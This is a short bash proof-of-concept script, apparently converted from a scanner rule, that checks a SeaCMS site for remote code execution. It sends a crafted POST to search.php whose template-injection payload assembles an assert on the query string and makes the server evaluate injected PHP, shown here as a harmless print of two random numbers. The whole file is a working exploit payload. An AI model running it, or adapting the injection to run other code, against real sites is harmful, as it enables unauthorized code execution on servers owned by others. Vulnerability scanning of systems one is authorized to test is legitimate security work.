#!/bin/bash
# Converted from pocs\seacms-rce.yml

r=$(( $RANDOM % (1000000000 - 800000000) + 800000000 ))
r1=$(( $RANDOM % (1000000000 - 800000000) + 800000000 ))

echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe POST "$1/search.php?print($r%2b$r1)" "Content-Type:application/x-www-form-urlencoded" "searchtype=5&searchword={if{searchpage:year}&year=:as{searchpage:area}}&area=s{searchpage:letter}&letter=ert{searchpage:lang}&yuyan=($_SE{searchpage:jq}&jq=RVER{searchpage:ver}&&ver=[QUERY_STRING]));/*
"
